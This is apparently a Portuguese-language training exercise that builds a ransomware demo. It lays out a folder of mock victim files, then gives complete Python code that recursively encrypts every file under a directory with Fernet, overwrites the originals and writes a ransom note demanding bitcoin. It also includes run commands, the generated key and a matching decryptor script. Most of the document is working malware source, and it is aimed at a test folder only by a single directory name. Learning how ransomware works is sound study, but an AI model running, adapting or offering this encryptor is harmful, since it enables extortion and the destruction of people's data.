#Ransoware

#Criar hierarquia de pastas

MALWARE
  test_files
    *senhas.txt
    *dados_confidenciais.txt
*ransoware.py

#Adicionar arquivos com os dados

*senhas.txt (Arquivo de senhas da vítima)
  senha1: DIO_2025@hackers!@#

*dados_confidenciais.txt (Arquivo de dados da vítima)
  Antonio P McTetas
  a.tetas@gmail.com
  (15)9233-1294

*ransoware.py (Código para criptografar os arquivos da vítima)
  from cryptography.fernet import Fernet
  import os
  
  #1. Gerar uma chave de criptografia e salvar
  def gerar_chave():
      chave = Fernet.generate_key() 
      with open("chave.key", "wb") as chave_file:
          chave_file.write(chave)
  
  #2. Carregar a chave salva
  def carregar_chave():
      return open("chave.key", "rb").read()
  
  #3. Criptografar um único arquivo
  def criptografar_arquivo(arquivo, chave):
      f = Fernet(chave)
      with open(arquivo, "rb") as file:
          dados = file.read()
      dados_encriptados = f.encrypt(dados)
      with open(arquivo, "wb") as file:
          file.write(dados_encriptados)
  
  #4. Encontrar arquivos para criptografar 
  def encontrar_arquivos(diretorio):
      lista = []
      for raiz, _, arquivos in os.walk(diretorio):
          for nome in arquivos:
              caminho = os.path.join(raiz, nome)
              if nome != "ransoware.py" and not nome.endswith(".key"):
                  lista.append(caminho)
      return lista 
  
  #5. Mensagem de resgate
  def criar_mensagem_resgate():
      with open("LEIA ISSO.txt", "w") as f:
          f.write("Seus arquivos foram criptografados!\n")
          f.write("Envia 1 bitcoin para o endereço X e envie o comprovante!\n")
          f.write("Depois disso, enviaremos a chave para você recuperar seus dados!\n")
  
  #6. Execução principal
  def main():
      gerar_chave()
      chave = carregar_chave()
      arquivos = encontrar_arquivos("test_files")
      for arquivo in arquivos:
          criptografar_arquivo(arquivo, chave)
      criar_mensagem_resgate()
      print("Ransoware executado! Arquivos criptografos!")
  
  if __name__=="__main__":
      main()


#Rodar arquivo no terminal
  python .\ransoware.py

#Os dados serão criptografados e será gerado um arquivo de chave.key e LEIA ISSO.txt

MALWARE
  test_files
    *senhas.txt
    *dados_confidenciais.txt
*ransoware.py
*chave.key
*LEIA ISSO.txt

*chave.key (Chave para descriptografar)
  6TDSONObPIeLvKlaP6hF_bYqDMsdLclOk7FObdOrm90=

*LEIA ISSO.txt (Texto definido anteriormente com dados para o resgate)
  Seus arquivos foram criptografados!
  Envia 1 bitcoin para o endere�o X e envie o comprovante!
  Depois disso, enviaremos a chave para voc� recuperar seus dados!


#Adicionar o arquivo descriptografar.py

MALWARE
  test_files
    *senhas.txt
    *dados_confidenciais.txt
*ransoware.py
*chave.key
*descriptografar.py
*LEIA ISSO.txt


*descriptografar.py (Código para descriptografar o arquivo)

  from cryptography.fernet import Fernet
  import os
  
  def carregar_chave():
      return open("chave.key", "rb").read()
  
  def descriptografar_arquivo(arquivo,chave):
      f = Fernet(chave)
      with open(arquivo, "rb") as file:
          dados = file.read()
          dados_descriptografados = f.decrypt(dados)
      with open(arquivo, "wb") as file:
          file.write(dados_descriptografados)
  
  def encontrar_arquivos(diretorio):
      lista = []
      for raiz, _, arquivos in os.walk(diretorio):
          for nome in arquivos:
              caminho = os.path.join(raiz, nome)
              if nome != "ransoware.py" and not nome.endswith(".key"):
                  lista.append(caminho)
      return lista 
  
  def main():
      chave = carregar_chave()
      arquivos = encontrar_arquivos("test_files")
      for arquivo in arquivos:
          descriptografar_arquivo(arquivo, chave)
      print("Arquivos restaurados com sucesso")
  
  if __name__ == "__main__":
      main()


*#Rodar arquivo no terminal (Desriptografa os arquivos usando a chave.key)
  python .\desciptografar.py

  
